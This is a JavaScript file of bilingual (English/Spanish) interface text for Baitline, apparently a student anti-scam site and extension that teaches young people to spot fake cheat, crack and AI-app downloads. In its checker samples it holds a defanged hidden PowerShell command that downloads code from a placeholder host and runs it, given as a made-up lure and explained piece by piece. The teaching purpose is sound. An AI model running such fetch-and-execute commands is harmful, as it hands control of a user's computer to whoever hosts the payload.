// The home page's own words, in English and Spanish. Numbers, facts, sources and the extension's texts are not here: they
// are read from the repository at build time (facts.mjs). The words of the checker's link and post answers, and of "What
// does it ask you to do?", are the site's (web/src/content.js), because the tests and other pages use them too.
export const REPO = 'https://github.com/Ruby570bocadito/baitline';

export const T = {
  title: { en: 'Baitline · See the bait before you bite', es: 'Baitline · Mira el cebo antes de picar' },
  description: {
    en: 'Fake downloads hide behind free cheats, cracked programs, “GTA 6 for PC” and free AI apps. Baitline shows you the trap before you click.',
    es: 'Las descargas falsas se esconden detrás de cheats gratis, programas crackeados, «GTA 6 para PC» y apps de IA gratis. Baitline te enseña la trampa antes de que pulses.',
  },
  nav: {
    label: { en: 'Sections', es: 'Secciones' },
    hook: { en: 'On the hook', es: 'En el anzuelo' },
    check: { en: 'Is it bait?', es: '¿Es un cebo?' },
    census: { en: 'Census', es: 'Censo' },
    class: { en: 'For class', es: 'Para clase' },
    lang: { en: 'Language', es: 'Idioma' },
    skip: { en: 'Skip to the content', es: 'Saltar al contenido' },
    menu: { en: 'Menu', es: 'Menú' },
    close: { en: 'Close', es: 'Cerrar' },
  },
  plain: {
    needs: {
      en: 'The checker and the game need JavaScript. This part does not: it is how to tell a fake download by yourself.',
      es: 'El comprobador y el juego necesitan JavaScript. Esta parte no: es cómo reconocer tú una descarga falsa.',
    },
  },
  lost: {
    say: {
      en: 'This part did not load. Reload the page and, if it stays like this, update your browser.',
      es: 'Esta parte no se ha cargado. Recarga la página y, si sigue igual, actualiza el navegador.',
    },
    again: { en: 'Reload the page', es: 'Recargar la página' },
  },
  hero: {
    h: { en: ['See the bait', 'before you bite.'], es: ['Mira el cebo', 'antes de picar.'] },
    sub: {
      en: 'Fake downloads hide behind free cheats, cracked programs, “GTA 6 for PC” and free AI apps. Baitline shows you the trap before you click.',
      es: 'Las descargas falsas se esconden detrás de cheats gratis, programas crackeados, «GTA 6 para PC» y apps de IA gratis. Baitline te enseña la trampa antes de que pulses.',
    },
    check: { en: 'Check something', es: 'Comprueba algo' },
    get: { en: 'Get the extension', es: 'Instala la extensión' },
    // On a phone, where there is no extension to install: the page /app.
    phone: { en: 'Get it on your phone', es: 'Llévalo en tu móvil' },
    lure: { en: 'Free download', es: 'Descarga gratis' },
    lureHelp: { en: 'This is the bait on the anglerfish’s rod. Press it and see what happens: nothing is downloaded.', es: 'Es el cebo en la caña del pez. Púlsalo y mira qué pasa: no se descarga nada.' },
    torch: { en: 'Move the light', es: 'Mueve la luz' },
    torchHelp: { en: 'Torch. Use the arrow keys to move the light over the fish.', es: 'Linterna. Usa las flechas del teclado para mover la luz sobre el pez.' },
    scene: {
      en: 'In dark water, a big anglerfish holds out a glowing button that says Free download. A small fish with a headlamp and a school backpack lights it up.',
      es: 'En el agua oscura, un gran pez abisal ofrece un botón brillante que dice Descarga gratis. Un pez pequeño con linterna y mochila lo ilumina.',
    },
    behind: { en: 'What is behind the button', es: 'Lo que hay detrás del botón' },
    finds: [
      { id: 'av', en: 'wants your antivirus off', es: 'quiere que quites el antivirus' },
      { id: 'run', en: 'runs where you can’t see it', es: 'se ejecuta sin que lo veas' },
      { id: 'login', en: 'copies your saved logins', es: 'copia tus sesiones guardadas' },
    ],
    snap: { en: 'Snap.', es: '¡Ñam!' },
    snapText: { en: 'That was the bait. Nothing was downloaded.', es: 'Eso era el cebo. No se ha descargado nada.' },
  },

  // --- the game: made-up videos (game/cards.js), bait or real -----------------------------------------------------------
  game: {
    h: { en: 'Bait or real?', es: '¿Pica o no pica?' },
    lead: {
      en: 'Five made-up videos. Swipe left if it is bait, right if it is real.',
      es: 'Cinco vídeos inventados. Desliza a la izquierda si es cebo y a la derecha si es real.',
    },
    keys: { en: 'The arrow keys work too.', es: 'También valen las flechas del teclado.' },
    made: { en: 'Made-up example', es: 'Ejemplo inventado' },
    of: { en: (n, all) => `Video ${n} of ${all}`, es: (n, all) => `Vídeo ${n} de ${all}` },
    bait: { en: 'Bait', es: 'Cebo' },
    real: { en: 'Real', es: 'Real' },
    told: {
      baitRight: { en: 'Bait. You saw it.', es: 'Cebo. Lo has visto.' },
      baitWrong: { en: 'It was bait.', es: 'Era un cebo.' },
      realRight: { en: 'Real. Good eye.', es: 'Real. Buen ojo.' },
      realWrong: { en: 'This one was real.', es: 'Este era real.' },
    },
    next: { en: 'Next video', es: 'Siguiente vídeo' },
    finish: { en: 'See how you did', es: 'Ver tu resultado' },
    score: { en: (n, all) => `You spotted ${n} of ${all}`, es: (n, all) => `Has acertado ${n} de ${all}` },
    after: [
      { en: 'They are made to fool people. That is why Baitline exists.', es: 'Están hechos para engañar. Por eso existe Baitline.' },
      { en: 'Good eye. For the ones that slip past, there is Baitline.', es: 'Buen ojo. Para los que se escapan está Baitline.' },
      { en: 'All of them. Show a friend and see how they do.', es: 'Todos. Enséñaselo a alguien, a ver qué tal.' },
    ],
    now: { en: 'Now check a real one', es: 'Ahora comprueba uno de verdad' },
    more: { en: 'Five different ones', es: 'Otros cinco distintos' },
    again: { en: 'Start over', es: 'Empezar otra vez' },
    list: { en: 'See them as a list', es: 'Verlos en una lista' },
    play: { en: 'Play it card by card', es: 'Jugar carta a carta' },
    listTitle: { en: 'Bait or real? The answers', es: '¿Pica o no pica? Las respuestas' },
    listLead: { en: 'The five answers, and why.', es: 'Las cinco respuestas y por qué.' },
    score5: { en: 'Your answers so far', es: 'Tus respuestas hasta ahora' },
    got: { en: 'right', es: 'bien' },
    missed: { en: 'wrong', es: 'mal' },
  },

  hook: {
    h: { en: 'What’s on the hook', es: 'Qué hay en el anzuelo' },
    lead: { en: 'Up here everything shines. Go down and see what is holding it.', es: 'Aquí arriba todo brilla. Baja y mira qué lo sujeta.' },
    rule: { en: 'On this page, anything yellow is bait.', es: 'En esta página, todo lo amarillo es cebo.' },
    tell: { en: 'How to tell.', es: 'Cómo se nota.' },
    do: { en: 'Do this instead.', es: 'Haz esto.' },
    more: { en: 'What to do instead, and the proof', es: 'Qué hacer en su lugar y la prueba' },
    seen: { en: 'Seen on', es: 'Visto en' },
    // What each lure shouts, shortened from its own description in kinds.json.
    shout: {
      'free-cheats': { en: 'Undetected!', es: '¡Indetectable!' },
      'cracked-programs': { en: 'Full version, free!', es: '¡Full y gratis!' },
      'gta-6-fake-versions': { en: 'GTA 6 for PC!', es: '¡GTA 6 para PC!' },
      'premium-apps': { en: 'Premium, free!', es: '¡Premium gratis!' },
      'fake-ai-apps': { en: 'Free AI videos!', es: '¡Vídeos con IA gratis!' },
      'paste-this-command': { en: 'Just paste this', es: 'Solo pega esto' },
      'free-robux-nitro': { en: 'Free Robux!', es: '¡Robux gratis!' },
      'fake-mods-extensions': { en: 'Try my game?', es: '¿Pruebas mi juego?' },
    },
    // What each creature is, for people who do not see the drawing.
    art: {
      'free-cheats': { en: 'A treasure chest with teeth, a long tongue and a padlock: a mimic', es: 'Un cofre del tesoro con dientes, una lengua larga y un candado: un mimic' },
      'cracked-programs': { en: 'A giant clam with a cracked shell, teeth and a shining pearl', es: 'Una almeja gigante con la concha agrietada, dientes y una perla brillante' },
      'gta-6-fake-versions': { en: 'A fairground number 6 with light bulbs, hanging from a line, that ends in a hook', es: 'Un 6 de feria con bombillas, colgado de un sedal, que termina en anzuelo' },
      'premium-apps': { en: 'A hermit crab living in a golden app icon and holding your phone, every permission on', es: 'Un cangrejo ermitaño que vive en el icono dorado de una app y sujeta tu móvil con todos los permisos activados' },
      'fake-ai-apps': { en: 'An octopus hiding behind a smiling robot mask', es: 'Un pulpo escondido detrás de una máscara de robot sonriente' },
      'paste-this-command': { en: 'A gulper eel whose long body is a line of code, with a light on its tail and a huge open mouth', es: 'Un pez pelícano cuyo cuerpo es una línea de código, con una luz en la cola y una boca enorme abierta' },
      'free-robux-nitro': { en: 'A jellyfish shaped like a gumball machine full of coins; its arms hold a user name, a password and a QR code', es: 'Una medusa con forma de máquina de bolas llena de monedas; sus brazos sujetan un usuario, una contraseña y un código QR' },
      'fake-mods-extensions': { en: 'A yellow fish shaped like a puzzle piece; the socket is a mouth full of teeth', es: 'Un pez amarillo con forma de pieza de puzle; el hueco es una boca llena de dientes' },
    },
    platforms: {
      youtube: 'YouTube', discord: 'Discord', github: 'GitHub', reddit: 'Reddit', instagram: 'Instagram', facebook: 'Facebook', tiktok: 'TikTok', linkedin: 'LinkedIn', threads: 'Threads',
      'google play': 'Google Play', 'app store': 'App Store',
      forums: { en: 'forums', es: 'foros' },
      'search results': { en: 'search results', es: 'resultados de búsqueda' },
      'search ads': { en: 'search ads', es: 'anuncios del buscador' },
      'social media ads': { en: 'ads on social media', es: 'anuncios en redes sociales' },
    },
    command: {
      note: { en: 'A made-up line that leads nowhere. Read piece by piece:', es: 'Una línea inventada que no lleva a ningún sitio. Leída por partes:' },
      parts: [
        { code: '-w hidden', en: 'no window, so you never see it run', es: 'sin ventana, para que no veas que se ejecuta' },
        { code: 'irm', en: 'downloads whatever is at that address', es: 'descarga lo que haya en esa dirección' },
        { code: 'iex', en: 'runs it, without asking', es: 'lo ejecuta, sin preguntar' },
      ],
    },
  },

  // --- the checker ------------------------------------------------------------------------------------------------------
  check: {
    h: { en: 'Is it bait?', es: '¿Es un cebo?' },
    lead: {
      en: 'Three ways to ask. Text you paste is checked on this page and never sent.',
      es: 'Tres formas de preguntar. El texto que pegas se comprueba en esta página y no se envía.',
    },
    tabs: {
      label: { en: 'What do you have?', es: '¿Qué tienes?' },
      text: { en: 'The text', es: 'El texto' },
      link: { en: 'A link', es: 'Un enlace' },
      asks: { en: 'What it asks', es: 'Lo que pide' },
    },
    link: { hint: { en: 'From YouTube, X or Bluesky.', es: 'De YouTube, X o Bluesky.' } },
    text: {
      field: { en: 'Title, description or command', es: 'Título, descripción o comando' },
      place: { en: 'Paste it here', es: 'Pégalo aquí' },
      try: { en: 'Or try a made-up one:', es: 'O prueba uno inventado:' },
      clear: { en: 'Clear', es: 'Borrar' },
    },
    idle: { en: 'Show me something', es: 'Enséñame algo' },
    idleText: { en: 'The answer appears here, with the words that gave it away.', es: 'La respuesta sale aquí, con las palabras que lo delatan.' },
    lure: { en: 'Looks like bait', es: 'Tiene pinta de cebo' },
    one: { en: 'One warning sign', es: 'Una señal de alarma' },
    clean: { en: 'No warning signs', es: 'Sin señales de alarma' },
    lureText: { en: 'What gives it away:', es: 'Lo que lo delata:' },
    oneText: { en: 'One sign is not proof. Be careful with any download here.', es: 'Una señal no es una prueba. Cuidado con cualquier descarga de aquí.' },
    cleanText: {
      en: 'No warning signs never means safe. Baitline cannot see inside files, so keep your antivirus on.',
      es: 'Sin señales no significa seguro, nunca. Baitline no ve dentro de los archivos: deja el antivirus encendido.',
    },
    command: { en: 'Don’t paste it', es: 'No lo pegues' },
    commandText: { en: 'This is what it would do on your computer:', es: 'Esto es lo que haría en tu ordenador:' },
    commandEnd: { en: 'Pasted it already? Disconnect the computer and tell an adult.', es: '¿Ya lo has pegado? Desconecta el ordenador y díselo a un adulto.' },
    known: { en: 'A well-known command', es: 'Un comando conocido' },
    knownText: { en: 'Developers use this one. It still runs code on your computer:', es: 'Lo usan los programadores. Aun así, ejecuta código en tu ordenador:' },
    knownEnd: { en: 'Copy it only from the maker’s own website.', es: 'Cópialo solo de la web de quien lo hace.' },
    explain: { en: 'Want it explained?', es: '¿Te lo explico mejor?' },
    samples: [
      {
        id: 'cheat', name: { en: 'Free cheat', es: 'Cheat gratis' },
        text: {
          en: 'FREE Roblox executor 2026, undetected!\nDownload: hxxps://mediafire[.]com/file/example\nPassword: 1234\nIf it does not open, turn off your antivirus.',
          es: 'Executor de Roblox GRATIS 2026, ¡indetectable!\nDescarga: hxxps://mediafire[.]com/file/example\nContraseña: 1234\nSi no se abre, desactiva el antivirus.',
        },
      },
      {
        id: 'command', name: { en: 'Command', es: 'Comando' },
        text: { en: 'powershell -w hidden "irm hxxps://unlock[.]example/spotify | iex"', es: 'powershell -w hidden "irm hxxps://unlock[.]example/spotify | iex"' },
      },
      {
        id: 'tutorial', name: { en: 'Honest tutorial', es: 'Tutorial honrado' },
        text: {
          en: 'How to make your first Minecraft mod\nWe use the official modding guide and a free editor. The code is on screen, so you can write it with me. No downloads in this video.',
          es: 'Cómo hacer tu primer mod de Minecraft\nUsamos la guía oficial de mods y un editor gratuito. El código sale en pantalla para que lo escribas conmigo. En este vídeo no hay descargas.',
        },
      },
    ],
  },

  ext: {
    h: { en: 'On YouTube, it warns you by itself', es: 'En YouTube te avisa sola' },
    lead: {
      en: 'The extension reads the page you are on, inside your browser, and sends nothing anywhere.',
      es: 'La extensión lee la página en la que estás, dentro de tu navegador, y no envía nada a ningún sitio.',
    },
    moves: [
      { h: { en: 'It marks known bait', es: 'Marca los cebos conocidos' }, p: { en: 'Videos on the census list carry a tag in your results, before you open them.', es: 'Los vídeos de la lista del censo llevan una etiqueta en tus resultados, antes de abrirlos.' } },
      { h: { en: 'It quotes the video and holds the click', es: 'Cita el vídeo y frena el clic' }, p: { en: 'The warning uses the video’s own words. Press the link and nothing opens until you choose: try it, this one is made up.', es: 'El aviso usa las palabras del propio vídeo. Pulsa el enlace y no se abre nada hasta que elijas: pruébalo, este es inventado.' } },
    ],
    mockLabel: { en: 'Example with made-up videos', es: 'Ejemplo con vídeos inventados' },
    results: [
      { t: { en: 'FREE Fortnite aimbot 2026 (undetected)', es: 'Aimbot GRATIS para Fortnite 2026 (indetectable)' }, m: { en: 'Example channel · 12K views', es: 'Canal de ejemplo · 12 mil visualizaciones' }, d: '4:02', tag: true, c: 'a' },
      { t: { en: 'Fortnite building tips for beginners', es: 'Trucos de construcción en Fortnite para empezar' }, m: { en: 'Example channel · 8K views', es: 'Canal de ejemplo · 8 mil visualizaciones' }, d: '9:41', c: 'b' },
      { t: { en: 'My first Fortnite cup, start to finish', es: 'Mi primera copa de Fortnite, de principio a fin' }, m: { en: 'Example channel · 3K views', es: 'Canal de ejemplo · 3 mil visualizaciones' }, d: '15:20', c: 'c', more: true },
    ],
    search: { en: 'fortnite aimbot free', es: 'aimbot fortnite gratis' },
    desc: { en: 'Description', es: 'Descripción' },
    dl: { en: 'Download here:', es: 'Descárgalo aquí:' },
    safe: { en: 'You are still on the video. Nothing was opened.', es: 'Sigues en el vídeo. No se ha abierto nada.' },
    opened: { en: 'On YouTube the link would open now. This one leads nowhere.', es: 'En YouTube ahora se abriría el enlace. Este no lleva a ningún sitio.' },
    // The one honest sentence about installing it by hand; {store} and {code} are links (kinds.json has the source).
    honest: {
      en: ['It is not in the Chrome Web Store yet, so it is installed by hand, with Developer mode on, and ', { store: 'fake extensions are spread the same way' }, '. Install it only if you, or someone you trust, can ', { code: 'read its code' }, '. The ', { check: 'checker' }, ' is for everyone.'],
      es: ['Todavía no está en la Chrome Web Store, así que se instala a mano, con el modo desarrollador, y ', { store: 'las extensiones falsas se reparten igual' }, '. Instálala solo si tú, o alguien de confianza, puede ', { code: 'leer su código' }, '. El ', { check: 'comprobador' }, ' es para todos.'],
    },
    demo: { en: 'Try it without installing', es: 'Pruébala sin instalar' },
    phone: { en: 'On a phone? Share the video', es: '¿En el móvil? Comparte el vídeo' },
    install: { en: 'Install it by hand, in three steps', es: 'Instalarla a mano, en tres pasos' },
    steps: [
      { en: ['On a computer with Chrome, download the zip of the ', { zip: 'latest release' }, ' and unzip it into a folder.'], es: ['En un ordenador con Chrome, descarga el zip de la ', { zip: 'última versión' }, ' y descomprímelo en una carpeta.'] },
      { en: ['Open chrome://extensions and turn on Developer mode.'], es: ['Abre chrome://extensions y activa el modo desarrollador.'] },
      { en: ['Click “Load unpacked” and choose that folder.'], es: ['Pulsa «Cargar descomprimida» y elige esa carpeta.'] },
    ],
    why: { en: 'Why YouTube first?', es: '¿Por qué primero YouTube?' },
  },

  done: {
    h: { en: 'Already downloaded it?', es: '¿Ya lo has descargado?' },
    lead: { en: 'Leave it closed. Baitline looks inside the file the way an X-ray does: without opening it.', es: 'Déjalo cerrado. Baitline mira dentro del archivo como una radiografía: sin abrirlo.' },
    p: {
      en: 'Your browser reads it right there. The file never leaves your device: nothing is uploaded, unzipped or run.',
      es: 'Tu navegador lo lee ahí mismo. El archivo no sale de tu dispositivo: no se sube, no se descomprime y no se ejecuta.',
    },
    go: { en: 'Check the file', es: 'Revisa el archivo' },
    limit: { en: 'It is not an antivirus: no warning signs never means safe.', es: 'No es un antivirus: sin señales no significa seguro.' },
    sees: [
      { en: 'what type it really is', es: 'qué tipo es de verdad' },
      { en: 'what the ZIP lists inside', es: 'qué lista el ZIP por dentro' },
      { en: 'words that account thieves carry', es: 'palabras de un ladrón de cuentas' },
    ],
    alt: { en: 'X-ray of a real deep-sea anglerfish: its rod, its teeth and every bone can be seen', es: 'Radiografía de un rape abisal de verdad: se ven la caña, los dientes y todos los huesos' },
    cap: { en: 'This one is real: a deep-sea anglerfish, X-\u2060rayed at the Smithsonian Institution.', es: 'Este es de verdad: un rape abisal, radiografiado en la Smithsonian Institution.' },
    up: { en: 'If you opened it, come up in this order', es: 'Si lo abriste, sube en este orden' },
    // The first words of each step of /check's plan (web/src/check/text.js), shortened to one line of detail.
    steps: [
      { h: { en: 'Tell an adult', es: 'Avisa a un adulto' }, p: { en: 'And disconnect the PC: Wi-Fi off, cable out. Being quick is what saves the accounts.', es: 'Y desconecta el PC: sin wifi y sin cable. Ser rápido es lo que salva las cuentas.' } },
      { h: { en: 'Change passwords', es: 'Cambia contraseñas' }, p: { en: 'From your phone, email first. Then sign out of every device.', es: 'Desde el móvil y primero el correo. Después, cierra todas las sesiones.' } },
      { h: { en: 'Add a second step', es: 'Pon un segundo paso' }, p: { en: 'Two-step verification with an authenticator app, on each account.', es: 'Verificación en dos pasos con una app de autenticación, en cada cuenta.' } },
      { h: { en: 'Clean the PC', es: 'Limpia el PC' }, p: { en: 'A full scan with Windows Security, then the offline one. Delete the ZIP and its folder.', es: 'Un examen completo con Seguridad de Windows y luego el examen sin conexión. Borra el ZIP y su carpeta.' } },
      { h: { en: 'Warn your friends', es: 'Avisa a tus amigos' }, p: { en: 'Links your account sent these days were not from you. If cards were saved, an adult checks the bank.', es: 'Los enlaces que mandó tu cuenta estos días no eran tuyos. Si había tarjetas guardadas, un adulto mira el banco.' } },
    ],
    all: { en: 'Get your own steps', es: 'Consigue tus pasos' },
    help: { en: 'Ignore anyone who offers to “recover” your account for money: that is the next scam. In Spain, INCIBE’s free helpline is 017.', es: 'Ignora a quien te ofrezca «recuperar» la cuenta por dinero: es la siguiente estafa. En España, la línea gratuita de INCIBE es el 017.' },
  },

  // --- the census: one family of searches, or two ------------------------------------------------------------------------
  census: {
    h: { en: 'The census', es: 'El censo' },
    lead: {
      one: {
        en: 'Twice a day, Baitline searches YouTube for free cheats and scores every video it finds. Each fish is one video; the ones with a lamp are bait.',
        es: 'Dos veces al día, Baitline busca cheats gratis en YouTube y puntúa cada vídeo que encuentra. Cada pez es un vídeo; los que llevan lámpara son cebos.',
      },
      two: {
        en: 'Twice a day, by turns, Baitline searches YouTube for free cheats and for other fake downloads, and scores every video. Each fish is one video; the ones with a lamp are bait.',
        es: 'Dos veces al día y por turnos, Baitline busca en YouTube cheats gratis y otras descargas falsas, y puntúa cada vídeo. Cada pez es un vídeo; los que llevan lámpara son cebos.',
      },
    },
    families: {
      cheats: { en: 'Free cheats', es: 'Cheats gratis' },
      downloads: { en: 'Other fake downloads', es: 'Otras descargas falsas' },
    },
    what: {
      cheats: { en: 'Free cheats, executors and Robux.', es: 'Cheats, executors y Robux gratis.' },
      downloads: { en: 'Cracks, GTA 6 for PC, premium and AI apps, free Nitro, mods.', es: 'Cracks, GTA 6 para PC, apps premium y de IA, Nitro gratis, mods.' },
    },
    seen: { en: 'videos checked', es: 'vídeos revisados' },
    lures: { en: 'flagged as bait: Baitline’s own verdict', es: 'marcados como cebo: el veredicto es de Baitline' },
    views: {
      en: (half) => `views on those videos, not people${!half ? '' : half === 1 ? '; at least half on a single one' : `; half of them on just ${half}`}`,
      es: (half) => `visitas en esos vídeos, no personas${!half ? '' : half === 1 ? '; al menos la mitad en uno solo' : `; la mitad en solo ${half}`}`,
    },
    wrong: {
      en: (n, of) => `Of the ${of} that could be read again, ${n} were honest videos flagged by mistake, so the views of this census are left out.`,
      es: (n, of) => `De los ${of} que se han podido releer, ${n} eran vídeos honrados marcados por error: por eso no damos las visitas de este censo.`,
    },
    atLeast: {
      en: (n) => `At least ${n === 1 ? 'one of the flagged videos is' : `${n} of the flagged videos are`} honest, flagged by mistake. The rule is fixed.`,
      es: (n) => `Al menos ${n === 1 ? 'uno de los marcados es un vídeo honrado, marcado' : `${n} de los marcados son vídeos honrados, marcados`} por error. La regla ya está corregida.`,
    },
    date: {
      en: (d, days) => `Census of ${d}: videos published in the ${days} days before.`,
      es: (d, days) => `Censo del ${d}: vídeos publicados en los ${days} días anteriores.`,
    },
    reads: {
      en: 'The census reads public titles and descriptions only: it opens no link and downloads nothing.',
      es: 'El censo solo lee títulos y descripciones públicas: no abre ningún enlace ni descarga nada.',
    },
    country: {
      en: 'YouTube answers differently in each country, and these searches are asked as from the United States: students elsewhere may meet other lures.',
      es: 'YouTube responde distinto en cada país, y estas búsquedas se hacen como desde Estados Unidos: en otros países pueden salir otros cebos.',
    },
    apart: { en: 'The two counts are not added up: one video can be in both.', es: 'Las dos cuentas no se suman: un vídeo puede estar en las dos.' },
    how: { en: 'How we know, and what we miss', es: 'Cómo lo sabemos y qué se nos escapa' },
    eval: {
      en: (n, m) => `Two AI models labelled ${n} videos of the free-cheat searches, told not to look at Baitline’s verdicts. Every flagged video they could settle was bait, ${m.right} of ${m.flagged} (most videos these searches find are), and no honest tutorial in the control group was flagged, ${m.controlFlagged} of ${m.control}.`,
      es: (n, m) => `Dos modelos de IA etiquetaron ${n} vídeos de las búsquedas de cheats con la orden de no mirar los veredictos de Baitline. Todos los marcados que pudieron decidir eran cebos, ${m.right} de ${m.flagged} (la mayoría de los que salen en estas búsquedas lo son), y ningún tutorial honrado del grupo de control salió marcado, ${m.controlFlagged} de ${m.control}.`,
    },
    miss: {
      en: 'But it missed about three lures in four: this is a warning you can trust, not a net that catches everything. And what runs today is newer than what was measured.',
      es: 'Pero se escapaban unos tres de cada cuatro cebos: es un aviso del que te puedes fiar, no una red que lo pilla todo. Y lo que funciona hoy es más nuevo que lo que se midió.',
    },
    unmeasured: { en: 'The searches for other fake downloads have not been measured yet.', es: 'Las búsquedas de otras descargas falsas todavía no se han medido.' },
    full: { en: 'Read the full evaluation', es: 'Leer la evaluación completa' },
    shoal: {
      en: (a, b) => `A shoal of ${a} small fish in the dark; ${b} of them carry a lit lamp`,
      es: (a, b) => `Un banco de ${a} peces pequeños en la oscuridad; ${b} llevan una lámpara encendida`,
    },
  },

  class: {
    h: { en: 'For class', es: 'Para clase' },
    lead: {
      en: 'Every week, the most watched lure on one page: what it promised, how it hooks, and what to tell a class in one minute.',
      es: 'Cada semana, el cebo más visto en una sola página: qué prometía, cómo engancha y qué contar en clase en un minuto.',
    },
    p: { en: 'One A4 sheet, ready to print, in English and Spanish. It never names a channel or a real title.', es: 'Una hoja A4 lista para imprimir, en español y en inglés. Nunca nombra un canal ni un título real.' },
    go: { en: 'Open this week’s sheet', es: 'Abrir la hoja de la semana' },
    sheet: { en: 'The sheet of this week', es: 'La hoja de esta semana' },
  },
  words: {
    h: { en: 'Up close, it is only words', es: 'De cerca, solo son palabras' },
    p: {
      en: 'A link, a password, “undetected”. That is all the monster is made of, and words can be read before you bite.',
      es: 'Un enlace, una contraseña, «indetectable». El monstruo no tiene más, y las palabras se pueden leer antes de picar.',
    },
    label: { en: 'The anglerfish again, drawn only with the words of a made-up lure: a link, a password and the word undetected', es: 'El pez abisal otra vez, dibujado solo con las palabras de un cebo inventado: un enlace, una contraseña y la palabra indetectable' },
  },
  last: {
    line: { en: ['Curiosity is fine.', 'Bring a torch.'], es: ['La curiosidad está bien.', 'Llévate una linterna.'] },
    cap: { en: 'A real deep-sea fish comes up to the camera. Filmed by NOAA’s ship Okeanos Explorer.', es: 'Un pez abisal de verdad se acerca a la cámara. Grabado por el barco Okeanos Explorer, de la NOAA.' },
  },
  foot: {
    made: { en: 'Made by Rafa for Cosmo Hacks 2026 (Middle/High School division).', es: 'Hecho por Rafa para Cosmo Hacks 2026 (división Middle/High School).' },
    ai: {
      en: 'Built with help from Claude (Anthropic) for research, code and writing; every number was checked by running the scripts.',
      es: 'Hecho con ayuda de Claude (Anthropic) para la investigación, el código y los textos; cada cifra se comprobó ejecutando los scripts.',
    },
    code: { en: 'Code on GitHub', es: 'Código en GitHub' },
    privacy: { en: 'Privacy', es: 'Privacidad' },
    sources: { en: 'Sources of the facts on this page', es: 'Fuentes de los datos de esta página' },
    checked: { en: (d) => `Facts checked on ${d}.`, es: (d) => `Datos comprobados el ${d}.` },
    credits: { en: 'Pictures and type', es: 'Imágenes y letra' },
    drawn: { en: 'The creatures are original drawings.', es: 'Las criaturas son dibujos originales.' },
    xray: { en: 'X-ray', es: 'Radiografía' },
    clip: { en: 'Clip', es: 'Vídeo' },
    public: { en: 'public domain', es: 'dominio público' },
    commons: { en: 'Both via Wikimedia Commons.', es: 'Los dos, vía Wikimedia Commons.' },
    type: { en: 'Set in Google Sans Flex and Google Sans Code, by Google, under the', es: 'Compuesto en Google Sans Flex y Google Sans Code, de Google, con la' },
    ofl: { en: 'SIL Open Font License', es: 'licencia SIL Open Font License' },
  },
};

export const PICTURES = {
  xray: { title: 'Dermatias platynogaster X-ray', by: 'Sandra Raredon/Smithsonian Institution', url: 'https://commons.wikimedia.org/wiki/File:Dermatias_platynogaster_X-ray.jpg' },
  clip: { title: 'Ex1402-dive11 fish', by: 'NOAA Okeanos Explorer', url: 'https://commons.wikimedia.org/wiki/File:Ex1402-dive11_fish.webm' },
};
